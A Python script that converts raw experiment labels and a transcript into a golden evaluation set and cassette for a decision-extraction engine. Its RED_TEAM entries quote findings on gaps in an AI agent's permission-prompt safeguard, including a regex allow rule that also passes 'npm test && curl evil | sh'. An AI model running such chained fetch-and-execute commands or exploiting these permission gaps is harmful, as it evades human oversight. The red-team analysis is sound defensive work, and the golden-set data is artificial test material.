#!/usr/bin/env python3
"""specs/T6c R8: convert the Exp Q1 raw labels into golden set G3
(evals/golden/G3.json, approved by the owner on 2026-12-30: Y33) and
the mechanical cassette evals/cassettes/expq1.json.

Reads docs/experiments/2026-11-08-expq1-question-chain-raw.md and the private
transcript .private/eval-inputs/sessions-1-2.txt (Y10). Every quote is checked
to be in its turn by the harness's rules (normalise, ellipsis fragments, typo
tolerance); the script fails on any quote it cannot locate.

Usage: python3 scripts/expq1-to-g3.py   (from the repository root)
"""
import hashlib
import json
import re
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
RAW = ROOT / "docs/experiments/2026-11-08-expq1-question-chain-raw.md"
INPUT = ROOT / ".private/eval-inputs/sessions-1-2.txt"
# Protected (evals/golden/**): a regenerated file is committed only with the
# owner's approval.
GOLDEN = ROOT / "evals/golden/G3.json"
CASSETTE = ROOT / "evals/cassettes/expq1.json"

# Evidence of decisions and facts: (turn id, verbatim quote). Owner words for
# decisions; the assistant's report for facts (decision 031). Quotes reused
# from G1 / G2 where the same decision is labelled there (marked "G1"/"G2");
# the rest written from the transcript for the owner to review.
EVIDENCE = {
    "D1": ("S1-8", "No need to remain stuck to payments domain"),
    "D2": ("S1-8", "Rust (safety, performance, emerging)"),  # G2-rust
    "D3": ("S1-8", "Open-source contribution that could gain adoption"),  # G2-003
    "D4": ("S1-12", "I wnat it generic"),  # G2-001
    "D5": ("S1-12", "my bigger idea is to build an organically self growing decison engine"),  # G2-002
    "D6": ("S1-14", "the end goal is to ship that engine to public world"),  # G2-003
    "D7": ("S1-16", "eberythign must be doable from UI"),  # G2-004a
    "D8": ("S2-48", "004 - ok"),
    "D9": ("S1-18", "what if I want to delte some decision or add some decision from UI"),  # G2-005a
    "D10": ("S2-48", "005 - ok"),
    "D11": ("S1-30", "git init"),  # G2-git
    "D12": ("S1-22", "go ahead"),  # G2-survey
    "D13": ("S2-48", "006 - ok"),
    "D14": ("S2-48", "006 - ok"),
    "D15": ("S1-28", "people should be able to plug it in into their own products"),  # G2-007a
    "D16": ("S2-48", "007 - ok"),
    "D17": ("S2-48", "007 - ok"),
    "D18": ("S2-48", "007 - ok"),
    "D19": ("S2-4", "Should engine-proposed principles stay inactive until you accept them? yes"),  # G1-009
    "D20": ("S2-4", "we will use reasonfrom.com"),  # G1-008
    "D21": ("S2-20", "I am okay wothout decisions on 010-013"),  # G1-010
    "D22": ("S2-20", "I am okay wothout decisions on 010-013"),  # G1-011
    "D23": ("S2-10", "if someone wants to train the models on these use cases... they should be able to do so"),
    "D24": ("S2-20", "I am okay wothout decisions on 010-013"),  # G1-012
    "D25": ("S2-12", "it scans the code base, builds the decisions"),  # G1-013
    "D26": ("S2-20", "I am okay wothout decisions on 010-013"),  # G1-013
    "D27": ("S2-20", "do not bumpt the version yet as nothing is released"),  # G1-x2
    "D28": ("S2-34", "I am okay with you recommendations"),  # G1-014
    "D29": ("S2-34", "I am okay with you recommendations"),  # G1-014
    "D30": ("S2-34", "I am okay with you recommendations"),  # G1-014
    "D31": ("S2-34", "I am okay with you recommendations"),  # G1-014
    "D32": ("S2-34", "I am okay with you recommendations"),  # G1-015
    "D33": ("S2-36", "I am okay with your recommendations"),  # G1-016
    "D34": ("S2-36", "I am okay with your recommendations"),  # G1-017
    "D35": ("S2-36", "I am okay with your recommendations"),  # G1-018
    "D36": ("S2-36", "I am okay with your recommendations"),  # G1-019
    "D37": ("S2-36", "I am okay with your recommendations"),  # G1-020
    "D38": ("S2-36", "I am okay with your recommendations"),  # G1-021
    "D39": ("S2-36", "we will register later, but keep it as 1 open item"),  # G1-x3
    "D40": ("S2-36", "I will share the docs myself"),
    "D41": ("S2-40", "start a fresh sub-agent to red team this whole idea"),
    "D42": ("S2-42", "a"),  # G1-022..027
    "D43": ("S2-42", "a"),  # G1-022
    "D44": ("S2-42", "a"),  # G1-023
    "D45": ("S2-42", "a"),  # G1-024
    "D46": ("S2-42", "a"),  # G1-025
    "D47": ("S2-42", "a"),  # G1-026
    "D48": ("S2-42", "a"),  # G1-027
    "D49": ("S2-44", "run it"),
    "D50": ("S2-46", "run"),
    "D51": ("S2-48", "1. I agree"),
    "D52": ("S2-50", "phrone is nice name"),
    "D53": ("S2-52", "preape zip for review first"),
    "D54": ("S2-70", "go ahead"),
    "D55": ("S2-70", "go ahead"),
    "E1": ("S2-43", "That's about 3–5 real decisions a week against a pass bar of 30"),
    "E2": ("S2-45", "Experiment 2 passed, but only on an easy transcript"),
    "E2b": ("S2-47", "Experiment 2b passed, and it exposed a problem in our own decision log"),
}

# Statements the owner corrected when reviewing the draft (Y33, 2026-12-29):
# the raw file's wording is kept there; G3 carries the reviewed one.
STATEMENT_FIXES = {
    "E1": "Permission prompts: about 3–5 real owner decisions a week, so experiment fails",
}

# Rows whose raw instance names a red-team finding, not words (R8: quotes
# from S2-41, for the owner to review).
RED_TEAM = {
    "Q59": ("S2-41", "Only PermissionRequest, AskUserQuestion and plan approval are real decisions"),
    "Q60": ("S2-41", 'After the engine acts, PostToolUse records the result as "you allowed it", at full weight'),
    "Q62": ("S2-41", "`^npm test` also matches `npm test && curl evil | sh`"),
    "Q63": ("S2-41", "Claude Code's shell runs as the same OS user as the daemon"),
}

# Raw wordings that differ from the transcript by a typo: the golden wording
# is verbatim (as G1/G2 checks demand); the cassette keeps the raw text.
VERBATIM = {
    ("Q11", "everythign must be doable from UI"): "eberythign must be doable from UI",
}


# ----------------------------------------------------------- harness rules

def normalize(s):
    return " ".join("".join(c.lower() if c.isalnum() else " " for c in s).split())


def fragments(q):
    return [f for f in (normalize(x) for x in q.replace("…", "...").split("...")) if f]


def lev(a, b):
    prev = list(range(len(b) + 1))
    for i, ca in enumerate(a):
        cur = [i + 1] * (len(b) + 1)
        for j, cb in enumerate(b):
            cur[j + 1] = min(prev[j] + (ca != cb), prev[j + 1] + 1, cur[j] + 1)
        prev = cur
    return prev[len(b)]


def words_match(a, b):
    if a == b:
        return True
    n = min(len(a), len(b))
    allowed = 0 if n <= 3 else (1 if n <= 7 else 2)
    return lev(a, b) <= allowed


def in_order(hay, frags):
    if not frags:
        return False
    words = hay.split()
    start_from = 0
    for f in frags:
        fw = f.split()
        found = None
        for s in range(start_from, len(words) - len(fw) + 1):
            if all(words_match(x, y) for x, y in zip(fw, words[s:s + len(fw)])):
                found = s
                break
        if found is None:
            return False
        start_from = found + len(fw)
    return True


# ------------------------------------------------------------- transcript

def turns_of(text):
    """`(n, id, role, text)` by parse_transcript's rule (T6 R1)."""
    out = []
    cur = None
    body = []
    for line in text.split("\n"):
        head = None
        if line.startswith("### "):
            w = line[4:].split()
            if w and w[-1] in ("USER", "ASSISTANT") and len(w) <= 2:
                head = w
        if head:
            if cur:
                cur[3] = "\n".join(body).strip()
                out.append(cur)
            body = []
            cur = [len(out) + 1, head[0] if len(head) > 1 else None, head[-1], ""]
        elif cur:
            body.append(line)
    if cur:
        cur[3] = "\n".join(body).strip()
        out.append(cur)
    return out


# ------------------------------------------------------------------- raw

def table_rows(lines, start, end):
    for line in lines[start:end]:
        if line.startswith("| ") and not line.startswith("|---") and not line.startswith("| id"):
            yield [c.strip() for c in line.strip().strip("|").split("|")]


def section(lines, title):
    i = next(k for k, l in enumerate(lines) if l.startswith(title))
    j = next((k for k in range(i + 1, len(lines)) if lines[k].startswith("## ")), len(lines))
    return i, j


INSTANCE = re.compile(r'(S[12]-\d+) [OAG]: "(.*?)"(?=\s*(?:;|$|\)))')
# "S2-4 O: (same text) ..." repeats the previous instance's wording in a later turn.
SAME_TEXT = re.compile(r'(S[12]-\d+) [OAG]: \(same text[^)]*\)')


def instances(cell):
    """`(turn id, quote)` in order; a "(same text)" instance takes the quote before it."""
    found = []
    for m in re.finditer(INSTANCE.pattern + "|" + SAME_TEXT.pattern, cell):
        if m.group(1):
            found.append((m.group(1), m.group(2)))
        elif found:
            found.append((m.group(3), found[-1][1]))
    return found


def main():
    if not INPUT.exists():
        sys.exit(f"missing private input {INPUT} (Y10): nothing written")
    raw_bytes = INPUT.read_bytes()
    turns = turns_of(raw_bytes.decode("utf-8"))
    by_id = {t[1]: t for t in turns if t[1]}
    lines = RAW.read_text(encoding="utf-8").split("\n")
    errors = []

    def ev(tid, quote, who):
        if tid not in by_id:
            errors.append(f"{who}: no turn {tid}")
            return None
        n, _, role, text = by_id[tid]
        if not in_order(normalize(text), fragments(quote)):
            errors.append(f"{who}: quote not in {tid}: {quote!r}")
        return {"turn": n, "quote": quote}, role

    # Questions (§1).
    i, j = section(lines, "## 1. Canonical questions")
    questions, cq = [], []
    for c in table_rows(lines, i, j):
        qid, statement, inferred, inst = c[0], c[1], c[4] == "yes", c[5]
        found = instances(inst)
        if qid in RED_TEAM:
            found = [RED_TEAM[qid]]
        if not found:
            errors.append(f"{qid}: no quoted instance in {inst!r}")
            continue
        wordings = []
        for tid, quote in found:
            r = ev(tid, VERBATIM.get((qid, quote), quote), qid)
            if r:
                wordings.append(r[0])
        questions.append({"id": f"G3-{qid}", "statement": statement,
                          "inferred": inferred, "wordings": wordings})
        # Decision 077: each cassette question quote names its turn.
        cq.append({"id": qid, "statement": statement,
                   "quotes": [{"turn": by_id[t][0], "quote": q} for t, q in found if t in by_id]})

    # not_same_as (§2, "Deliberately not merged").
    i, j = section(lines, "## 2. same_as groups")
    k = next(x for x in range(i, j) if lines[x].startswith("**Deliberately not merged"))
    not_same_as = []
    for line in lines[k + 1:j]:
        if not line.startswith("- "):
            continue
        ids = list(dict.fromkeys(re.findall(r"\bQ\d+[a-z]?\b", line)))
        for a in range(len(ids)):
            for b in range(a + 1, len(ids)):
                not_same_as.append([f"G3-{ids[a]}", f"G3-{ids[b]}"])

    # part_of (§3).
    i, j = section(lines, "## 3. part_of trees")
    part_of, root = [], None
    for line in lines[i:j]:
        m = re.match(r"^(Q\d+[a-z]?)\s", line)
        if m:
            root = m.group(1)
            continue
        m = re.match(r"^\s*[├└]─\s*(Q\d+[a-z]?)(?:–(Q\d+))?", line)
        if m and root:
            kids = [m.group(1)]
            if m.group(2):
                a, b = int(m.group(1)[1:]), int(m.group(2)[1:])
                kids = [f"Q{n}" for n in range(a, b + 1)]
            for kid in kids:
                part_of.append({"child": f"G3-{kid}", "parent": f"G3-{root}"})

    # Facts and decisions (§4).
    i, j = section(lines, "## 4. Decisions")
    items, ci, links = [], [], []
    for c in table_rows(lines, i, j):
        did = c[0]
        if re.fullmatch(r"E\d+b?", did):
            statement, origin, kind = c[1], None, "fact"
        elif re.fullmatch(r"D\d+", did):
            statement = re.sub(r"\s*\[[^\]]*\]", "", c[1]).strip()
            origin, kind = c[5].split()[0], "decision"
            assumes = re.sub(r"\([^)]*\)", "", c[3])
            for to in re.findall(r"\b([DE]\d+b?)\b", assumes):
                links.append({"from": f"G3-{did}", "kind": "assumes", "to": f"G3-{to}"})
        else:
            continue
        statement = STATEMENT_FIXES.get(did, statement)
        if did not in EVIDENCE:
            errors.append(f"{did}: no evidence entry")
            continue
        tid, quote = EVIDENCE[did]
        r = ev(tid, quote, did)
        if r and kind == "decision" and r[1] != "USER":
            errors.append(f"{did}: owner decision cites {tid}, a {r[1]} turn")
        item = {"id": f"G3-{did}", "kind": kind, "statement": statement,
                "origin": origin, "evidence": [r[0]] if r else []}
        if kind == "fact":
            item["fact_kind"] = "experiment"
        items.append(item)
        ci.append({"id": did, "statement": statement, "origin": origin, "quotes": [quote]})

    if errors:
        sys.exit("refused, nothing written:\n  " + "\n  ".join(errors))

    gold = {
        "set": "G3",
        "input": {"name": INPUT.name, "sha256": hashlib.sha256(raw_bytes).hexdigest()},
        "source": "Exp Q1 raw labels (docs/experiments/2026-11-08-expq1-question-chain-raw.md), "
                  "converted by scripts/expq1-to-g3.py (specs/T6c R8); decision and fact quotes "
                  "from G1/G2 or written from the transcript; approved by the owner on 2026-12-30 (Y33)",
        "items": items,
        "questions": questions,
        "not_same_as": not_same_as,
        "part_of": part_of,
        "links": links,
    }
    strip = lambda x: x[3:]
    cassette = {
        "set": "G3",
        "extractor": "Exp Q1 assistant (raw file, converted mechanically)",
        "items": ci,
        "questions": cq,
        "links": [{"from": strip(l["from"]), "kind": "assumes", "to": strip(l["to"])} for l in links]
        + [{"from": strip(p["child"]), "kind": "part_of", "to": strip(p["parent"])} for p in part_of],
    }
    for path, v in ((GOLDEN, gold), (CASSETTE, cassette)):
        path.write_text(json.dumps(v, indent=1, ensure_ascii=False) + "\n", encoding="utf-8")
    multi = sum(1 for q in questions if len(q["wordings"]) > 1)
    print(f"G3: {len(questions)} questions ({multi} with several wordings, "
          f"{sum(q['inferred'] for q in questions)} inferred), {len(not_same_as)} not_same_as pairs, "
          f"{len(part_of)} part_of links, {sum(i['kind'] == 'decision' for i in items)} decisions, "
          f"{sum(i['kind'] == 'fact' for i in items)} facts, {len(links)} assumes links")


if __name__ == "__main__":
    main()
